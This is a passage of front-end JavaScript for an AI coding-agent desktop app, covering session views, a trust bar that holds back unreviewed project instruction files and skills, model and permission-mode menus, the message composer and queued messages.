    // Clicking the side session makes it the one you work in (the other moves to the side).
    x.el.onclick = x === side ? () => { const was = S.current; S.current = side.id; S.split = was; showCurrent(); } : null;
  }
  observeHistory(v, side);
  renderToc(v);
  renderBrowserPane(v, false);
  const empty = !v || (!v.data.messages.length && !v.data.archive?.length && !v.busy);
  document.body.classList.toggle('is-home', empty && !side);
  // In split view the home screen would cover both sessions: an empty session shows a short hint instead.
  $('#hero').hidden = !empty || !!side;
  if (empty && !side) Panels.renderHero();
  else Panels.renderStageHeader?.(S.activeStageTab || 'browser');
  if (v) v.el.classList.toggle('split-empty', !!side && empty);
  $('#sessionTitle').textContent = v ? v.data.title : '';
  const d = v?.data || { model: S.settings.defaultModel, effort: S.settings.effort, mode: S.settings.mode };
  $('#modelSel').value = v ? d.model : usableModel(d.model);
  if (!$('#modelSel').value) $('#modelSel').value = usableModel(d.model);
  $('#effortSel').value = d.effort || 'high';
  setMode(d.mode || 'ask');
  syncPills(); updateComposer(); updateCtx();
  renderMissionBar(v); updateFloatIsland(); renderApprovalDock(); renderVerificationStatus(v);
  renderQueue();
  renderCrashRecoveryBanner(v);
  Panels.renderSessions(false); Panels.renderPlan(); Panels.renderToolActivity(); Panels.renderProof(); Panels.renderChanges(); Panels.renderUsage(); Panels.renderProcs(); Panels.renderStatus(); Panels.refreshTreeMarks();
  if (!$('#problemsBody').hidden && $('#problemsBody').dataset.project !== (S.project || '')) Panels.renderProblems?.();
  else Panels.renderProblemEvidence();
  if (S.lens === 'mission') Panels.renderMissionDeck?.();
  if ($('#mapBody') && !$('#mapBody').hidden) Panels.renderMap?.();
  syncChatScroll(v);
}

async function setProject(p, keepSession) {
  const ok = await api.useProject(p);
  if (!ok) { toast('Folder not found: ' + p); return; }
  const changedProject = S.project && S.project !== p;
  S.project = p;
  if (changedProject) {
    S.bit = null;
    S.bitPending = null;
    S.git = null;
  }
  if (changedProject && typeof Editor !== 'undefined') Editor.closeAll?.(true);
  S.settings = await api.getSettings();
  $('#projectName').textContent = baseName(p);
  $('#projectBtn').title = p;
  if (!keepSession) { const cur = currentView(); if (!cur || cur.data.projectDir !== p) S.current = null; }
  showCurrent();
  await Promise.allSettled([
    loadCustomCommands(),
    Panels.loadTree(),
    Panels.refreshGit(),
    Panels.renderSessions(true),
    renderTrustBar(),
  ]);
}

// A project's instruction files (AGENTS.md, DROPs.md, …) and skills reach the agent only after the
// user trusts that exact content. This bar says what is waiting and asks main for the native review.
async function renderTrustBar() {
  const bar = $('#trustBar');
  if (!bar) return;
  const project = S.project;
  let st = null;
  try { st = project ? await api.trustStatus(project) : null; } catch { st = null; }
  if (project !== S.project) return;
  bar.replaceChildren();
  const files = st && !st.instructions?.trusted ? st.instructions.files || [] : [];
  const skills = st?.skills || [];
  if ((!files.length && !skills.length) || S.trustBarDismissed === project) { bar.hidden = true; return; }
  const text = h('span', 'trust-text');
  const parts = [];
  if (files.length) parts.push(`instruction files (${files.slice(0, 3).join(', ')}${files.length > 3 ? `, +${files.length - 3}` : ''})`);
  if (skills.length) parts.push(`${skills.length} skill${skills.length === 1 ? '' : 's'}`);
  text.textContent = `The agent is not using this project's ${parts.join(' and ')} until you review and trust them.`;
  bar.append(text);
  const actions = h('span', 'trust-actions');
  const button = (label, title, run) => {
    const b = h('button', 'btn sm', label); b.type = 'button'; b.title = title;
    b.onclick = async () => {
      b.disabled = true;
      try {
        const r = await run();
        if (r?.error) toast(r.error);
      } catch (e) { toast(e.message); }
      await renderTrustBar();
    };
    return b;
  };
  if (files.length) actions.append(button('Review instructions', 'Shows the file list and hash in a system dialog before trusting', () => api.trustInstructions(project)));
  for (const k of skills.slice(0, 3)) {
    actions.append(button(`${k.integrity === 'modified' ? 'Re-trust' : 'Trust'} skill: ${k.name}`, `${k.description || ''}\n${k.file}`, () => api.skillsTrust(k.file, k.sha256)));
  }
  const close = h('button', 'icon-btn'); close.type = 'button'; close.title = 'Hide for this project'; close.setAttribute('aria-label', 'Hide');
  close.innerHTML = icon('x', 'xs');
  close.onclick = () => { S.trustBarDismissed = project; bar.hidden = true; };
  actions.append(close);
  bar.append(actions);
  bar.hidden = false;
}

async function pickProject() { const p = await api.openProject(); if (p) await setProject(p); }
async function openScratchProject() {
  try {
    const project = await api.createScratchProject();
    await setProject(project);
  } catch (error) { toast(`Could not create a scratch project: ${error.message}`); }
}

// ---------- composer ----------
function modelUsable(x) {
  if (!x || x.id.startsWith('__') || x.disabled) return false;
  if (x.provider === 'Gemini') return !!S.settings?.hasGemini;
  if (x.provider === 'Claude') return !!S.settings?.hasAnthropic;
  if (x.provider === 'Auto') {
    return !!S.settings?.hasKey || !!(S.info?.models || []).some((m) => !m.id.startsWith('__') && m.id !== 'auto' && !m.disabled && m.provider !== 'Auto' && modelUsable(m));
  }
  return true; // local & configured OpenAI-compatible models
}
function usableModel(id) {
  const models = S.info?.models || [];
  const ok = modelUsable;
  const m = models.find((x) => x.id === id);
  if (m && ok(m)) return id;
  return (models.find(ok) || m || models[0])?.id || id || 'auto';
}
function syncPills() {
  const m = (S.info?.models || []).find((x) => x.id === $('#modelSel').value);
  $('#modelLabel').textContent = m ? m.label : $('#modelSel').value;
  $('#effortLabel').textContent = $('#effortSel').value;
  const mode = $('#modeSeg button.on')?.dataset.mode || 'ask';
  $('#optsLabel').textContent = `${MODES[mode]?.label || ({ ask: 'Ask first', 'auto-edit': 'Auto edit' }[mode] || 'Read only')} · ${$('#effortSel').value}`;
  $('#optsBtn').classList.toggle('warn', mode === 'yolo');
  const hm = $('#homeModelBtn');
  if (hm) {
    const model = $('#modelSel').value;
    const label = model === 'auto' ? 'Auto · cost-optimized' : m?.label || model;
    hm.textContent = model === 'fusion' ? 'Fusion' : label;
    hm.title = label;
  }
}
const MODES = {
  plan: { label: 'Read only', icon: 'eye', desc: 'Inspect files and plan.' },
  sandbox: { label: 'Sandbox', icon: 'box', desc: 'Run commands in Docker with approval prompts.' },
  'auto-review': { label: 'Auto review', icon: 'shieldCheck', desc: 'Approve routine Docker checks. Block risky commands.' },
  yolo: { label: 'Full auto', icon: 'zap', desc: 'Edit and run routine commands automatically. Desktop access asks first.' },
};
const EFFORT_DESCS = {
  low: 'Fastest, minimal reasoning',
  medium: 'Balanced speed and depth',
  high: 'Deeper analysis for harder tasks',
  xhigh: 'Thorough multi-step reasoning',
  max: 'Maximum reasoning depth',
};
function setMode(mode) {
  $$('#modeSeg button').forEach((b) => b.classList.toggle('on', b.dataset.mode === mode));
  if ($('#optsLabel')) syncPills();
  const hmd = $('#homeModeBtn');
  if (hmd) {
    const eff = $('#effortSel')?.value || S.settings?.effort || 'high';
    hmd.textContent = `${MODES[mode]?.label || ({ ask: 'Ask first', 'auto-edit': 'Auto edit' }[mode] || 'Read only')} · ${eff}`;
  }
}
let closeModelMenu;
function openModelMenu(anchor = $('#homeModelBtn')) {
  if (closeModelMenu) { closeModelMenu(); return; }
  closeOptsMenu();
  const sel = $('#modelSel');
  const composer = $('.composer-wrap');
  const titlebar = $('.titlebar');
  if (!sel || !composer || !anchor) return;
  const menu = h('div', 'opts-menu home-model-menu');
  menu.setAttribute('role', 'dialog');
  menu.setAttribute('aria-label', 'Select model');
  const groups = [...sel.children].filter((el) => el.tagName === 'OPTGROUP');
  const searchWrap = h('div', 'mm-search');
  searchWrap.innerHTML = `${icon('search', 'xs mm-search-ic')}<input type="text" class="mm-search-input" placeholder="Search models…" aria-label="Search models" />`;
  const searchInput = $('input', searchWrap);
  menu.appendChild(searchWrap);

  const listWrap = h('div', 'mm-list');
  menu.appendChild(listWrap);

  const makeRow = (opt) => {
    const btn = h('button', 'om-row' + (opt.value === sel.value ? ' on' : ''));
    btn.type = 'button';
    btn.disabled = opt.disabled;
    btn.title = opt.textContent;
    btn.dataset.label = `${opt.textContent || ''} ${opt.value}`.toLowerCase();
    btn.innerHTML = `<span class="om-text"><b></b></span>${opt.value === sel.value ? icon('check', 'sm om-check') : ''}`;
    $('b', btn).textContent = opt.textContent;
    btn.onclick = () => {
      sel.value = opt.value;
      sel.dispatchEvent(new Event('change'));
      const hm = $('#homeModelBtn');
      if (hm) hm.textContent = opt.value === 'auto' ? 'Auto · cost-optimized' : opt.textContent;
      closeModelMenu?.(true);
    };
    return btn;
  };

  const groupEls = [];
  if (groups.length) {
    for (const grp of groups) {
      const opts = [...grp.children];
      if (!opts.length) continue;
      const hasActive = opts.some((o) => o.value === sel.value);
      const isAuto = grp.label.toLowerCase() === 'auto';
      const sec = h('div', 'mm-group' + (hasActive || isAuto ? ' open' : ''));
      const head = h('button', 'mm-group-head');
      head.type = 'button';
      head.innerHTML = `${icon('chevronRight', 'xs mm-chev')}<span class="mm-group-name"></span><span class="mm-group-count">${opts.filter((o) => !o.value.startsWith('__')).length}</span>`;
      $('.mm-group-name', head).textContent = grp.label;
      head.setAttribute('aria-expanded', sec.classList.contains('open') ? 'true' : 'false');
      const body = h('div', 'mm-group-body');
      for (const opt of opts) body.appendChild(makeRow(opt));
      const group = { sec, head, body, label: grp.label.toLowerCase(), expanded: hasActive || isAuto };
      head.onclick = () => {
        const next = !sec.classList.contains('open');
        sec.classList.toggle('open', next);
        head.setAttribute('aria-expanded', next ? 'true' : 'false');
        if (!searchInput.value.trim()) group.expanded = next;
      };
      sec.append(head, body);
      listWrap.appendChild(sec);
      groupEls.push(group);
    }
  } else {
    listWrap.appendChild(h('div', 'om-title', 'Model'));
    for (const opt of [...sel.options]) {
      listWrap.appendChild(makeRow(opt));
    }
  }

  const emptyEl = h('div', 'mm-empty', 'No matching models');
  emptyEl.hidden = true;
  listWrap.appendChild(emptyEl);

  searchInput.oninput = () => {
    const q = searchInput.value.trim().toLowerCase();
    listWrap.scrollTop = 0;
    let anyVisible = false;
    if (groupEls.length) {
      for (const g of groupEls) {
        const rows = [...g.body.querySelectorAll('.om-row')];
        const groupMatch = q && g.label.includes(q);
        let matchCount = 0;
        for (const r of rows) {
          const hit = !q || groupMatch || (r.dataset.label || '').includes(q);
          r.hidden = !hit;
          if (hit) matchCount++;
        }
        g.sec.hidden = matchCount === 0;
        const expanded = q ? matchCount > 0 : g.expanded;
        g.sec.classList.toggle('open', expanded);
        g.head.setAttribute('aria-expanded', String(expanded));
        if (matchCount > 0) anyVisible = true;
      }
    } else {
      for (const r of listWrap.querySelectorAll('.om-row')) {
        const hit = !q || (r.dataset.label || '').includes(q);
        r.hidden = !hit;
        if (hit) anyVisible = true;
      }
    }
    emptyEl.hidden = anyVisible;
  };
  searchInput.onkeydown = (e) => {
    if (e.key === 'Enter') {
      const first = [...listWrap.querySelectorAll('.om-row:not(:disabled)')].find((r) => !r.hidden && r.getClientRects().length);
      if (first) { e.preventDefault(); first.click(); }
    }
  };

  const footer = h('div', 'mm-footer');
  const refresh = h('button', 'icon-btn mm-refresh');
  refresh.type = 'button';
  refresh.title = 'Refresh model catalogs';
  refresh.setAttribute('aria-label', refresh.title);
  refresh.innerHTML = icon('refresh', 'sm');
  refresh.onclick = async () => {
    refresh.disabled = true;
    refresh.setAttribute('aria-busy', 'true');
    try {
      await reloadModels(true);
      if (!menu.isConnected) return;
      const search = searchInput.value;
      closeModelMenu?.();
      openModelMenu(anchor);
      const nextSearch = $('.mm-search-input');
      if (nextSearch) { nextSearch.value = search; nextSearch.dispatchEvent(new Event('input')); }
    } catch (e) { toast(e.message || 'Could not refresh models'); }
    finally { refresh.disabled = false; refresh.removeAttribute('aria-busy'); }
  };
  const footBtn = h('button', 'om-row mm-settings');
  footBtn.type = 'button';
  footBtn.innerHTML = `${icon('settings', 'sm')}<span>Manage providers</span>`;
  footBtn.onclick = () => { closeModelMenu?.(); Panels.openSettings('providers'); };
  footer.append(footBtn, refresh);
  menu.appendChild(footer);

  const listeners = new AbortController();
  const position = () => {
    if (!anchor.getClientRects().length || !composer.getClientRects().length) { closeModelMenu?.(); return; }
    const gap = 8;
    const top = (titlebar?.getBoundingClientRect().bottom || 0) + gap;
    const viewportBottom = innerHeight - gap;
    const frame = composer.getBoundingClientRect();
    const trigger = anchor.getBoundingClientRect();
    // Prefer the space above the question dock. In a short window, give the list room to scroll.
    const bottom = Math.min(viewportBottom, Math.max(frame.top - gap, top + 224));
    const left = Math.max(gap, frame.left + gap);
    const right = Math.min(innerWidth - gap, frame.right - gap);
    menu.style.maxHeight = `${Math.min(420, bottom - top)}px`;
    menu.style.maxWidth = `${right - left}px`;
    menu.style.bottom = `${innerHeight - bottom}px`;
    menu.style.left = `${Math.max(left, Math.min(trigger.left, right - menu.offsetWidth))}px`;
  };
  const observer = new ResizeObserver(position);
  closeModelMenu = (restoreFocus = false) => {
    listeners.abort();
    observer.disconnect();
    menu.remove();
    anchor.setAttribute('aria-expanded', 'false');
    closeModelMenu = undefined;
    if (restoreFocus) anchor.focus({ preventScroll: true });
  };
  document.body.appendChild(menu);
  anchor.setAttribute('aria-expanded', 'true');
  position();
  if (!menu.isConnected) return;
  observer.observe(composer);
  if (titlebar) observer.observe(titlebar);
  window.addEventListener('resize', position, { signal: listeners.signal });
  document.addEventListener('pointerdown', (e) => {
    if (!menu.contains(/** @type {Node} */ (e.target)) && !anchor.contains(/** @type {Node} */ (e.target))) closeModelMenu?.();
  }, { signal: listeners.signal });
  document.addEventListener('keydown', (e) => {
    if (e.key !== 'Escape') return;
    e.preventDefault();
    e.stopPropagation();
    closeModelMenu?.(true);
  }, { capture: true, signal: listeners.signal });
  searchInput.focus({ preventScroll: true });
}
window.openModelMenu = openModelMenu;
// Permission mode and reasoning effort popover.
let cleanupOptsMenu;
function openOptsMenu(anchor) {
  closeModelMenu?.();
  if ($('.opts-menu.opts-panel')) { closeOptsMenu(); return; }
  const btn = (anchor && anchor.nodeType === 1 ? anchor : null) || $('#optsBtn');
  const keyboardOpened = btn.matches(':focus-visible');
  const menu = h('div', 'opts-menu opts-panel');
  menu.setAttribute('role', 'menu');
  const o = currentOpts();
  const efforts = [...$('#effortSel').options].map((x) => x.value);
  const effortLabel = (value) => value.charAt(0).toUpperCase() + value.slice(1);
  const effortProgress = (value) => `${Math.max(0, efforts.indexOf(value)) / Math.max(1, efforts.length - 1) * 100}%`;

  const selectedMode = ['review', 'spec'].includes(o.mode) ? 'plan' : o.mode;
  const legacyMode = { ask: 'Ask first', 'auto-edit': 'Auto edit', review: 'Review', spec: 'Spec-First' }[o.mode];
  const modeSummary = legacyMode ? `This session uses ${legacyMode}.` : MODES[selectedMode]?.desc;
  const modesHtml = Object.entries(MODES).map(([k, m]) => {
    const selected = k === selectedMode;
    return `
      <button type="button" class="perm-option${selected ? ' on' : ''}" data-mode="${k}" role="menuitemradio" aria-checked="${selected}" aria-labelledby="permission-label-${k}" ${selected ? 'aria-describedby="permission-summary"' : ''} title="${esc(m.desc)}">
        <span class="perm-option-icon" aria-hidden="true">${icon(m.icon, 'sm')}</span>
        <span class="perm-option-copy">
          <span id="permission-label-${k}">${m.label}</span>
          ${selected ? `<span class="perm-summary" id="permission-summary">${esc(modeSummary)}</span>` : ''}
        </span>
        ${selected ? `<span class="perm-check" aria-hidden="true">${icon('check', 'sm')}</span>` : ''}
      </button>`;
  }).join('');

  menu.innerHTML = `
    <div class="perm-section">
      <div class="perm-head">Permission mode</div>
      <div class="perm-options">${modesHtml}</div>
      ${modeSummary && !MODES[selectedMode] ? `<p class="perm-legacy-summary">${esc(modeSummary)}</p>` : ''}
    </div>
    <div class="effort-section">
      <div class="effort-head">
        <div class="effort-title" id="permission-effort-title">Reasoning effort</div>
        <span class="effort-current" aria-hidden="true">${esc(effortLabel(o.effort))}</span>
      </div>
      <div class="effort-steps" role="radiogroup" aria-labelledby="permission-effort-title" style="--effort-count:${efforts.length || 1};--effort-progress:${effortProgress(o.effort)}">
        ${efforts.map((ev) => {
          return `<button type="button" class="effort-step" data-effort="${ev}" role="radio" aria-checked="${ev === o.effort}" title="${esc(EFFORT_DESCS[ev] || '')}">
            <span class="effort-dot" aria-hidden="true"></span><span>${effortLabel(ev)}</span>
          </button>`;
        }).join('')}
      </div>
    </div>`;

  $$('[data-mode]', menu).forEach((b) => (b.onclick = () => {
    setMode(b.dataset.mode);
    persistOpts();
    closeOptsMenu();
    $('#input').focus();
  }));
  $$('[data-effort]', menu).forEach((b) => (b.onclick = () => {
    const val = b.dataset.effort;
    $('#effortSel').value = val;
    setMode(currentOpts().mode);
    persistOpts();
    $('.effort-current', menu).textContent = effortLabel(val);
    $('.effort-steps', menu).style.setProperty('--effort-progress', effortProgress(val));
    $$('[data-effort]', menu).forEach((el) => {
      el.setAttribute('aria-checked', String(el.dataset.effort === val));
    });
  }));

  const wrap = $('.composer-wrap');
  const titlebar = $('.titlebar');
  const positionMenu = () => {
    if (!wrap.getClientRects().length || !btn.getClientRects().length) { closeOptsMenu(); return; }
    const gap = 8;
    const bounds = wrap.getBoundingClientRect();
    const anchorBounds = btn.getBoundingClientRect();
    const top = titlebar.getBoundingClientRect().bottom + gap;
    // The approval dock is part of the composer wrap. Anchor to the trigger so the menu can overlap it.
    const bottom = Math.min(window.innerHeight - gap, anchorBounds.top - gap);
    menu.style.maxHeight = `${Math.max(0, Math.min(520, bottom - top))}px`;
    menu.style.bottom = `${window.innerHeight - bottom}px`;

    const left = Math.max(gap, bounds.left + gap);
    const right = Math.min(window.innerWidth - gap, bounds.right - gap);
    menu.style.maxWidth = `${right - left}px`;
    menu.style.left = `${Math.max(left, Math.min(anchorBounds.left, right - menu.offsetWidth))}px`;
  };
  const observer = new ResizeObserver(positionMenu);
  cleanupOptsMenu = () => {
    observer.disconnect();
    window.removeEventListener('resize', positionMenu);
    btn.setAttribute('aria-expanded', 'false');
  };
  document.body.appendChild(menu);
  btn.setAttribute('aria-expanded', 'true');
  positionMenu();
  if (!menu.isConnected) return;
  observer.observe(wrap);
  observer.observe(titlebar);
  window.addEventListener('resize', positionMenu);
  document.addEventListener('mousedown', outsideOpts);
  document.addEventListener('keydown', escOpts, true);
  if (keyboardOpened) ($('.perm-option.on', menu) || $('.perm-option', menu))?.focus();
}
window.openOptsMenu = openOptsMenu;
function closeOptsMenu() {
  $('.opts-menu.opts-panel')?.remove();
  cleanupOptsMenu?.();
  cleanupOptsMenu = undefined;
  document.removeEventListener('mousedown', outsideOpts);
  document.removeEventListener('keydown', escOpts, true);
}
function outsideOpts(e) { if (!(/** @type {Element} */ (e.target)).closest('.opts-menu, #optsBtn, #homeModeBtn')) closeOptsMenu(); }
function escOpts(e) {
  if (e.key !== 'Escape') return;
  e.stopPropagation();
  const trigger = $('#optsBtn[aria-expanded="true"], #homeModeBtn[aria-expanded="true"]');
  closeOptsMenu();
  trigger?.focus();
}
function currentOpts() { return { model: $('#modelSel').value, effort: $('#effortSel').value, mode: $('#modeSeg button.on')?.dataset.mode || 'ask' }; }
function persistOpts() {
  const v = currentView(); const o = currentOpts();
  syncPills();
  if (v) {
    if (v.lastModelRequest && v.lastModelRequest.model !== o.model) v.lastModelRequest = null;
    Object.assign(v.data, o); api.setSessionOptions(v.id, o);
  }
  Object.assign(S.settings, { defaultModel: o.model, effort: o.effort, mode: o.mode });
  api.setSettings({ defaultModel: o.model, effort: o.effort, mode: o.mode });
  Panels.renderStatus();
}
async function stopCurrentRun() {
  const v = currentView();
  if (!v?.busy || v.stopping) return;
  v.stopping = true;
  const previousLabel = v.workLabel;
  setWorking(v, true, 'Stopping');
  updateComposer();
  try {
    const result = await api.stop(v.id);
    if (result === false || result?.error) throw new Error(result?.error || 'Could not stop the task');
  } catch (error) {
    v.stopping = false;
    if (v.busy) setWorking(v, true, previousLabel);
    if (currentView() === v) { updateComposer(); toast(error.message || 'Could not stop the task'); }
  }
}
function updateComposer() {
  const v = currentView();
  const busy = !!v?.busy;
  const hasText = !!$('#input').value.trim() || S.attachments.length > 0;
  $('#composer').classList.toggle('is-busy', busy);
  if (!busy && v) v.stopping = false;
  $('#stopBtn').hidden = !busy;
  $('#stopBtn').disabled = !!(busy && v?.stopping);
  $('#sendBtn').hidden = busy && !hasText;
  $('#sendBtn').disabled = !hasText;
  const sendKey = !busy && sendWithCtrl() ? 'Ctrl+Enter' : 'Enter';
  const shortcuts = $('#busyChatShortcuts');
  const dict = window.UI_STRINGS?.[S.settings?.uiLanguage] || window.UI_STRINGS?.en || {};
  const hint = dict.busyHint || 'Enter send · Ctrl+Enter queue · Alt+Enter steer';
  const askPh = dict.askPlaceholder || 'Message DROPs…';
  const prompt = $('#busyComposerPrompt');
  shortcuts.hidden = !busy;
  prompt.hidden = !busy;
  if (busy && (shortcuts.textContent !== hint || prompt.firstElementChild?.textContent !== askPh)) {
    shortcuts.textContent = hint;
    prompt.replaceChildren(...[askPh, ...hint.split(' · ')].map((label) => h('span', '', label)));
  }
  $('#sendBtn').title = `${dict.send || 'Send'} (${sendKey})`;
  $('#sendBtn').setAttribute('aria-label', $('#sendBtn').title);
  $('#input').placeholder = askPh;
  $('.plus-send-modes').hidden = !busy;
  $('#queueMessageBtn .pm-label').textContent = dict.queueMessage || 'Queue';
  $('#steerMessageBtn .pm-label').textContent = dict.steerMessage || 'Steer';
  for (const button of $$('.plus-send-modes button')) button.disabled = !hasText;
  updateCtxMentions();
}

let composerDraftKey;
const composerDrafts = new Map();
function clearComposerDrafts() {
  composerDrafts.clear();
  $('#input').value = '';
  S.attachments = [];
  renderAttachments();
}
function syncComposerDraft(v) {
  const next = JSON.stringify([S.project, v?.id || null]);
  if (next === composerDraftKey) return;
  const input = $('#input');
  if (composerDraftKey != null) {
    if (input.value || S.attachments.length) composerDrafts.set(composerDraftKey, { text: input.value, images: S.attachments });
    else composerDrafts.delete(composerDraftKey);
  }
  composerDraftKey = next;
  const draft = composerDrafts.get(next);
  composerDrafts.delete(next);
  input.value = draft?.text || '';
  S.attachments = draft?.images || [];
  autosize(); renderAttachments();
}

function resendPrompt(v, prompt) {
  if (v.busy) { toast('Wait for the agent to finish.'); return; }
  if (!prompt) { toast('This turn’s original message is unavailable.'); return; }
  return doSend(v, prompt.text, prompt.images || []);
}

function restoreComposerPrompt(v, prompt) {
  if (v.id !== S.current) return;
  const input = $('#input');
  input.value = [input.value, prompt.text].filter(Boolean).join('\n\n');
  S.attachments.push(...(prompt.images || []));
  autosize(); renderAttachments(); updateComposer(); input.focus();
}

function updateCtxMentions() {
  const box = $('#ctxMentions');
  const t = $('#input');
  if (!box || !t) return;
  const tokens = [];
  const seen = new Set();
  for (const m of (t.value || '').matchAll(/(?:^|\s)(@[^\s@]+)/g)) {
    const tok = m[1];
    if (!seen.has(tok) && tok.length > 1) { seen.add(tok); tokens.push(tok); }
  }
  box.innerHTML = '';
  box.hidden = !tokens.length;
  for (const tok of tokens.slice(0, 8)) {
    const chip = h('span', 'ctx-chip');
    const ic = tok === '@git' || tok === '@diff' ? 'branch' : tok === '@terminal' ? 'terminal' : tok === '@errors' ? 'alert' : tok.startsWith('@folder:') ? 'folder' : tok.startsWith('@url:') ? 'globe' : tok === '@codebase' ? 'search' : 'file';
    chip.innerHTML = `${icon(ic, 'xs')}<span class="ctx-tok"></span><button type="button" class="ctx-x" title="Remove context">${icon('x', 'xs')}</button>`;
    $('.ctx-tok', chip).textContent = tok;
    $('.ctx-x', chip).onclick = () => {
      const escTok = tok.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      t.value = t.value.replace(new RegExp(`(^|\\s)${escTok}(?=\\s|$)`, 'g'), '$1').replace(/\s{2,}/g, ' ').trimStart();
      autosize(); updateComposer(); t.focus();
    };
    box.appendChild(chip);
  }
}

function insertComposerTrigger(token) {
  const t = $('#input');
  if (!t) return;
  t.focus();
  if (token.startsWith('/')) {
    t.value = token;
    t.selectionStart = t.selectionEnd = token.length;
  } else {
    const start = t.selectionStart ?? t.value.length;
    const end = t.selectionEnd ?? start;
    const before = t.value.slice(0, start);
    const pad = before && !/\s$/.test(before) ? ' ' : '';
    const ins = pad + token;
    t.value = before + ins + t.value.slice(end);
    const pos = start + ins.length;
    t.selectionStart = t.selectionEnd = pos;
  }
  autosize();
  updateComposer();
  t.dispatchEvent(new Event('input', { bubbles: true }));
}

(() => {
  const plusBtn = $('#plusBtn');
  const plusMenu = $('#plusMenu');
  if (plusBtn && plusMenu) {
    const items = () => [...plusMenu.querySelectorAll('.plus-item:not(:disabled)')].filter((item) => !item.closest('[hidden]'));
    const closePlus = (returnFocus = false) => {
      if (plusMenu.hidden) return;
      plusMenu.hidden = true;
      plusBtn.setAttribute('aria-expanded', 'false');
      if (returnFocus) plusBtn.focus();
    };
    const openPlus = (focusFirst = false) => {
      plusMenu.hidden = false;
      plusBtn.setAttribute('aria-expanded', 'true');
      if (focusFirst) items()[0]?.focus();
    };
    plusBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      if (plusMenu.hidden) openPlus(false); else closePlus(false);
    });
    plusBtn.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
        e.preventDefault();
        openPlus(false);
        const list = items();
        (e.key === 'ArrowDown' ? list[0] : list[list.length - 1])?.focus();
      } else if (e.key === 'Escape') {
        closePlus(true);
      }
    });
    plusMenu.addEventListener('keydown', (e) => {
      const list = items();
      const idx = list.indexOf(document.activeElement);
      if (e.key === 'Escape') { e.preventDefault(); closePlus(true); }
      else if (e.key === 'ArrowDown') { e.preventDefault(); list[(idx + 1) % list.length]?.focus(); }
      else if (e.key === 'ArrowUp') { e.preventDefault(); list[(idx - 1 + list.length) % list.length]?.focus(); }
      else if (e.key === 'Home') { e.preventDefault(); list[0]?.focus(); }
      else if (e.key === 'End') { e.preventDefault(); list[list.length - 1]?.focus(); }
    });
    plusMenu.addEventListener('click', (e) => {
      const item = (/** @type {Element} */ (e.target)).closest('.plus-item');
      if (!item) return;
      closePlus(false);
      const insert = item.getAttribute('data-insert');
      if (insert) insertComposerTrigger(insert);
    });
    document.addEventListener('click', (e) => {
      if (!plusMenu.hidden && !(/** @type {Element} */ (e.target)).closest('.plus-wrap')) closePlus(false);
    });
  }
})();

/** Messages waiting for this session, shown above the composer, each with Run/Tell now and Cancel. */
let queueSeq = 0;
async function renderQueue() {
  const bar = $('#queueBar'); const v = currentView();
  if (!bar) return;
  const my = ++queueSeq;
  const items = v && api.taskQueued ? (await api.taskQueued(v.id).catch(() => [])).filter((item) => !item.quiet) : [];
  if (my !== queueSeq) return;
  bar.innerHTML = '';
  bar.hidden = !items.length;
  for (const it of items) {
    const row = h('div', 'queue-item');
    row.innerHTML = `<span class="q-ic">${icon(it.restored ? 'history' : 'list', 'xs')}</span><span class="q-text"></span><span class="q-note"></span><button class="btn ghost sm q-edit" type="button">Edit</button><button class="btn ghost sm q-first" type="button" title="Move to front of queue">${icon('arrowUp', 'xs')}</button><button class="btn ghost sm q-run" type="button"></button><button class="btn ghost sm q-cancel" title="Cancel this message">${icon('x', 'xs')}</button>`;
    $('.q-text', row).textContent = it.prompt.replace(/\s+/g, ' ').slice(0, 140);
    $('.q-text', row).title = it.prompt;
    $('.q-note', row).textContent = it.restored ? 'waiting since the app restarted' : '';
    $('.q-run', row).textContent = v.busy ? 'Send now' : 'Run now';
    $('.q-run', row).onclick = async () => { const r = await api.taskRunNow(it.task_id); if (r?.error) toast(r.error); else if (r?.steered) toast('Moved to the current task'); renderQueue(); };
    $('.q-edit', row).onclick = async () => {
      const prompt = await promptText('Edit queued message', '', it.prompt, 'Save', true);
      if (prompt == null) return;
      const result = await api.taskUpdateQueued(v.id, it.task_id, { prompt }).catch((error) => ({ error: error.message }));
      if (result.error) { toast(result.error); return; }
      const bubble = v.el.querySelector(`.msg-user[data-task="${CSS.escape(it.task_id)}"] .bubble`);
      if (bubble) { bubble.textContent = result.prompt; bubble.parentElement._prompt.text = result.prompt; }
      renderQueue();
    };
    const first = $('.q-first', row);
    first.hidden = it === items[0];
    first.onclick = async () => {
      const result = await api.taskUpdateQueued(v.id, it.task_id, { moveFirst: true }).catch((error) => ({ error: error.message }));
      if (result.error) toast(result.error);
      renderQueue();
    };
    $('.q-cancel', row).onclick = async () => {
      await api.taskCancel(it.task_id);
      const u = v.el.querySelector(`.msg-user[data-task="${CSS.escape(it.task_id)}"]`);
      const t = u?.querySelector('.tag'); if (t) { t.innerHTML = icon('x', 'xs') + 'Cancelled — not sent'; t.classList.add('done'); }
      renderQueue();
    };
    bar.appendChild(row);
  }
}
function autosize() {
  const t = $('#input');
  const maxH = document.body.classList.contains('is-home') ? 220 : 280;
  t.style.height = 'auto';
  const nextH = Math.min(t.scrollHeight, maxH);
  t.style.height = nextH + 'px';
  t.style.overflowY = t.scrollHeight > maxH ? 'auto' : 'hidden';
}
function insertAtCursor(s) {
  const t = $('#input'); const a = t.selectionStart, b = t.selectionEnd;
  t.value = t.value.slice(0, a) + s + t.value.slice(b);
  t.selectionStart = t.selectionEnd = a + s.length; t.focus(); autosize(); updateComposer();
}
function updateCtx() {
  const u = currentView()?.data.usage;
  const limit = S.settings?.compactAt || 180000;
  const pct = u ? Math.min(1, u.context / contextMax()) : 0;
  $('#ctxArc').style.strokeDashoffset = String(94.25 * (1 - pct));
  $('#ctxArc').style.stroke = u && u.context > limit * 0.85 ? 'var(--warn)' : 'var(--accent)';
  $('#ctxText').textContent = u ? fmtTok(u.context) : '0';
  $('#ctxRing').hidden = !u?.context;
  $('#ctxRing').title = u ? `${fmtTok(u.context)} tokens in context · auto-compacts at ${fmtTok(limit)}` : 'Context window used';
}

// attachments
async function addAttachedFile(file) {
  if (!file) return;
  if (/^image\/(png|jpeg|gif|webp)$/.test(file.type)) { return addImageFile(file); }
  const draft = composerDraftKey;
  const fullPath = String(api.filePathFor?.(file) || file.path || '');
  const proj = String(S.project || '');
  const norm = (s) => s.replace(/\\/g, '/').replace(/\/+$/, '');
